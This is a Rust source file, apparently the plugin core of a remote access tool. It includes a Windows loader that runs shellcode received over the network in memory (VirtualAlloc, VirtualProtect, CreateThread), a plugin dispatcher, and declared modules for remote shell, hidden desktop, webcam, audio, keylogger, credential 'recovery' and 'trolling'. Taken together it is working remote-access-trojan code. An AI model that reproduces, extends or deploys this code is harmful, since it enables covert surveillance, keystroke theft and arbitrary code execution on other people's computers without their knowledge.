use anyhow::Result;
use async_trait::async_trait;
use shared::protocol::response::{ClientResponse, ResponseStatus};
use std::ffi::c_void;
use std::sync::Arc;
use tokio::sync::mpsc;

pub type MessageHandler = extern "C" fn(action_id: u16, data: *const u8, len: usize);

pub struct HostState {
    pub response_sender: mpsc::Sender<ClientResponse>,
    pub handlers: std::sync::RwLock<std::collections::HashMap<u16, MessageHandler>>,
}

/// Concept of what the C/C++ shellcode would receive
#[repr(C)]
pub struct HostInterface {
    pub state: *mut c_void,
    pub send_response:
        extern "C" fn(state: *mut c_void, plugin_id: u16, data: *const u8, len: usize),
    pub log_info: extern "C" fn(state: *mut c_void, msg: *const std::ffi::c_char),
    pub register_message_handler:
        extern "C" fn(state: *mut c_void, plugin_id: u16, handler: MessageHandler),
}

extern "C" fn impl_send_response(state: *mut c_void, plugin_id: u16, data: *const u8, len: usize) {
    if state.is_null() {
        return;
    }
    let host_state = unsafe { &*(state as *const HostState) };

    let payload = if data.is_null() || len == 0 {
        None
    } else {
        Some(unsafe { std::slice::from_raw_parts(data, len) }.to_vec())
    };

    let response = ClientResponse {
        origin_plugin_id: plugin_id,
        status: ResponseStatus::Success,
        message: None,
        data: payload,
    };

    if let Err(e) = host_state.response_sender.try_send(response) {
        tracing::warn!("Failed to send dynamic plugin response: {}", e);
    }
}

extern "C" fn impl_log_info(_state: *mut c_void, msg: *const std::ffi::c_char) {
    if msg.is_null() {
        return;
    }
    if let Ok(m) = unsafe { std::ffi::CStr::from_ptr(msg) }.to_str() {
        tracing::info!("[Plugin] {}", m);
    }
}

extern "C" fn impl_register_message_handler(
    state: *mut c_void,
    plugin_id: u16,
    handler: MessageHandler,
) {
    if state.is_null() {
        return;
    }
    let host_state = unsafe { &*(state as *const HostState) };

    if let Ok(mut handlers) = host_state.handlers.write() {
        tracing::info!(
            "Registered dynamic message handler for plugin ID {}",
            plugin_id
        );
        handlers.insert(plugin_id, handler);
    }
}

/// The base trait for all remote administration plugins.
#[async_trait]
pub trait Plugin: Send + Sync {
    /// The numeric ID of the plugin used for fast routing over the network.
    fn id(&self) -> u16;

    /// The name of the plugin, e.g., "sysinfo", "shell"
    fn name(&self) -> &'static str;

    /// Handle an incoming message specifically for this plugin
    async fn handle_message(&self, action_id: u16, payload: &[u8]) -> Result<Option<Vec<u8>>>;
}

pub struct StreamingState {
    pub shell: std::sync::atomic::AtomicBool,
    pub desktop: std::sync::atomic::AtomicBool,
    pub audio: std::sync::atomic::AtomicBool,
    pub webcam: std::sync::atomic::AtomicBool,
    pub chat: std::sync::atomic::AtomicBool,
    pub bench: std::sync::atomic::AtomicBool,
}

impl Default for StreamingState {
    fn default() -> Self {
        Self::new()
    }
}

impl StreamingState {
    #[must_use]
    pub fn new() -> Self {
        Self {
            shell: std::sync::atomic::AtomicBool::new(false),
            desktop: std::sync::atomic::AtomicBool::new(false),
            audio: std::sync::atomic::AtomicBool::new(false),
            webcam: std::sync::atomic::AtomicBool::new(false),
            chat: std::sync::atomic::AtomicBool::new(false),
            bench: std::sync::atomic::AtomicBool::new(false),
        }
    }

    pub fn is_active(&self) -> bool {
        self.shell.load(std::sync::atomic::Ordering::SeqCst)
            || self.desktop.load(std::sync::atomic::Ordering::SeqCst)
            || self.audio.load(std::sync::atomic::Ordering::SeqCst)
            || self.webcam.load(std::sync::atomic::Ordering::SeqCst)
            || self.chat.load(std::sync::atomic::Ordering::SeqCst)
            || self.bench.load(std::sync::atomic::Ordering::SeqCst)
    }
}

pub struct PluginManager {
    plugins: std::collections::HashMap<u16, Box<dyn Plugin>>,
    dynamic_wrappers: std::collections::HashMap<u16, DynamicPluginWrapper>,
    host_state: Arc<HostState>,
    streaming_active: Arc<StreamingState>,
}

impl PluginManager {
    #[must_use]
    pub fn new(response_sender: mpsc::Sender<ClientResponse>) -> Self {
        Self {
            plugins: std::collections::HashMap::new(),
            dynamic_wrappers: std::collections::HashMap::new(),
            host_state: Arc::new(HostState {
                response_sender,
                handlers: std::sync::RwLock::new(std::collections::HashMap::new()),
            }),
            streaming_active: Arc::new(StreamingState::new()),
        }
    }

    pub fn register(&mut self, plugin: Box<dyn Plugin>) {
        tracing::info!("Registered plugin: {} (ID: {})", plugin.name(), plugin.id());
        self.plugins.insert(plugin.id(), plugin);
    }

    pub async fn dispatch(
        &self,
        plugin_id: u16,
        action_id: u16,
        payload: &[u8],
    ) -> Result<Option<Vec<u8>>> {
        if let Some(plugin) = self.plugins.get(&plugin_id) {
            plugin.handle_message(action_id, payload).await
        } else {
            // Check if dynamic plugin registered a handler
            let handler_opt = {
                let lock = self.host_state.handlers.read().unwrap();
                lock.get(&plugin_id).copied()
            };

            if let Some(handler) = handler_opt {
                handler(action_id, payload.as_ptr(), payload.len());
                // Dynamic plugins use send_response asynchronously, so we return None here
                Ok(None)
            } else {
                tracing::warn!(
                    "Plugin ID '{}' not found in static or dynamic handlers",
                    plugin_id
                );
                Ok(None)
            }
        }
    }

    /// Returns a cloneable reference to the streaming flag.
    #[must_use]
    pub fn streaming_flag(&self) -> Arc<StreamingState> {
        self.streaming_active.clone()
    }

    /// Check if any streaming plugin (e.g. remote desktop) is currently active.
    #[must_use]
    pub fn is_streaming_active(&self) -> bool {
        self.streaming_active.is_active()
    }

    /// Dynamically load a plugin from memory (sRDI / PIC shellcode)
    #[cfg(windows)]
    pub fn load_dynamic_plugin(
        &mut self,
        id: u16,
        name: &'static str,
        payload: &[u8],
    ) -> Result<()> {
        use windows::Win32::System::Memory::{
            MEM_COMMIT, MEM_RELEASE, MEM_RESERVE, PAGE_EXECUTE_READ, PAGE_PROTECTION_FLAGS,
            PAGE_READWRITE, VirtualAlloc, VirtualFree, VirtualProtect,
        };
        use windows::Win32::System::Threading::CreateThread;

        tracing::info!(
            "Starting in-memory PIC execution for plugin: {} (ID: {})",
            name,
            id
        );

        unsafe {
            let size = payload.len();

            let addr = VirtualAlloc(None, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

            if addr.is_null() {
                return Err(anyhow::anyhow!("VirtualAlloc failed to allocate memory"));
            }

            std::ptr::copy_nonoverlapping(payload.as_ptr(), addr.cast::<u8>(), size);

            let mut old_protect = PAGE_PROTECTION_FLAGS(0);
            let protect_res = VirtualProtect(addr, size, PAGE_EXECUTE_READ, &raw mut old_protect);

            if protect_res.is_err() {
                let _ = VirtualFree(addr, 0, MEM_RELEASE);
                return Err(anyhow::anyhow!(
                    "VirtualProtect failed to change memory permissions"
                ));
            }

            let state_ptr = Arc::into_raw(self.host_state.clone()) as *mut c_void;
            let host_interface = Box::new(HostInterface {
                state: state_ptr,
                send_response: impl_send_response,
                log_info: impl_log_info,
                register_message_handler: impl_register_message_handler,
            });
            let interface_ptr = Box::into_raw(host_interface);

            type ThreadStartRoutine = unsafe extern "system" fn(*mut c_void) -> u32;
            let entry_point: ThreadStartRoutine = std::mem::transmute(addr);

            let thread_handle = CreateThread(
                None,
                0,
                Some(entry_point),
                Some(interface_ptr as *const c_void),
                windows::Win32::System::Threading::THREAD_CREATION_FLAGS(0),
                None,
            );

            if let Ok(handle) = thread_handle {
                tracing::info!(
                    "Successfully injected and executed PIC plugin '{}' at {:?}",
                    name,
                    addr
                );
                self.dynamic_wrappers.insert(
                    id,
                    DynamicPluginWrapper {
                        base_address: addr,
                        interface_ptr,
                        state_ptr,
                        thread_handle: handle,
                    },
                );
                Ok(())
            } else {
                let _ = VirtualFree(addr, 0, MEM_RELEASE);
                let _ = Box::from_raw(interface_ptr);
                let _ = Arc::from_raw(state_ptr as *const HostState);
                Err(anyhow::anyhow!("CreateThread failed"))
            }
        }
    }

    #[cfg(not(windows))]
    pub fn load_dynamic_plugin(
        &mut self,
        _id: u16,
        _name: &'static str,
        _payload: &[u8],
    ) -> Result<()> {
        tracing::warn!("In-memory PIC execution is currently only supported on Windows.");
        Err(anyhow::anyhow!("Unsupported OS for dynamic plugin loading"))
    }
}

/// A wrapper around a dynamically loaded plugin
pub struct DynamicPluginWrapper {
    pub base_address: *mut std::ffi::c_void,
    pub interface_ptr: *mut HostInterface,
    pub state_ptr: *mut std::ffi::c_void,
    #[cfg(windows)]
    pub thread_handle: windows::Win32::Foundation::HANDLE,
}

impl Drop for DynamicPluginWrapper {
    fn drop(&mut self) {
        #[cfg(windows)]
        let thread_exited = unsafe {
            use windows::Win32::Foundation::{CloseHandle, WAIT_OBJECT_0};
            use windows::Win32::System::Memory::{MEM_RELEASE, VirtualFree};
            use windows::Win32::System::Threading::WaitForSingleObject;

            // Wait up to 5 seconds for the plugin thread to exit before freeing its memory.
            const TIMEOUT_MS: u32 = 5_000;
            let wait_result = WaitForSingleObject(self.thread_handle, TIMEOUT_MS);
            let exited = wait_result == WAIT_OBJECT_0;

            if exited {
                let _ = CloseHandle(self.thread_handle);
                let _ = VirtualFree(self.base_address, 0, MEM_RELEASE);
            } else {
                tracing::error!(
                    "Dynamic plugin thread did not exit within {}ms — leaking resources to prevent Use-After-Free crash",
                    TIMEOUT_MS
                );
                let _ = CloseHandle(self.thread_handle);
            }
            exited
        };

        #[cfg(not(windows))]
        let thread_exited = true;

        if thread_exited {
            unsafe {
                if !self.interface_ptr.is_null() {
                    let _ = Box::from_raw(self.interface_ptr);
                }
                if !self.state_ptr.is_null() {
                    let _ = Arc::from_raw(self.state_ptr as *const HostState);
                }
            }
        }
    }
}

unsafe impl Send for DynamicPluginWrapper {}
unsafe impl Sync for DynamicPluginWrapper {}

// ---------------------------------------------------------
// Example implementation of a default plugin
// ---------------------------------------------------------

pub struct SystemInfoPlugin;

impl Default for SystemInfoPlugin {
    fn default() -> Self {
        Self::new()
    }
}

impl SystemInfoPlugin {
    #[must_use]
    pub fn new() -> Self {
        Self
    }
}

#[async_trait]
impl Plugin for SystemInfoPlugin {
    fn id(&self) -> u16 {
        1
    }

    fn name(&self) -> &'static str {
        "sysinfo"
    }

    async fn handle_message(&self, _action_id: u16, _payload: &[u8]) -> Result<Option<Vec<u8>>> {
        tracing::info!("Gathering system info...");

        let mut info = std::collections::HashMap::new();
        info.insert("os".to_string(), std::env::consts::OS.to_string());
        info.insert("arch".to_string(), std::env::consts::ARCH.to_string());

        let encoded = serde_json::to_vec(&info)?;
        Ok(Some(encoded))
    }
}

pub mod shell;
pub use shell::ShellPlugin;

pub mod filemanager;
pub use filemanager::FileManagerPlugin;

#[cfg(windows)]
pub mod dxgi_capture;

pub mod remotedesktop;
pub use remotedesktop::RemoteDesktopPlugin;

pub mod avnc;

pub mod taskmanager;
pub use taskmanager::TaskManagerPlugin;

pub mod audio;
pub use audio::AudioPlugin;

pub mod webcam;
pub use webcam::WebcamPlugin;

pub mod clipboard;
pub mod registry;

pub use clipboard::ClipboardPlugin;
pub use registry::RegistryPlugin;

pub mod misc;
pub use misc::MiscPlugin;

pub mod chat;
pub use chat::ChatPlugin;

pub mod env;
pub use env::EnvPlugin;

pub mod recovery;
pub use recovery::RecoveryPlugin;

pub mod network_bench;
pub use network_bench::NetworkBenchPlugin;

pub mod trolling;
pub use trolling::TrollPlugin;

pub mod keylogger;
pub use keylogger::KeyloggerPlugin;
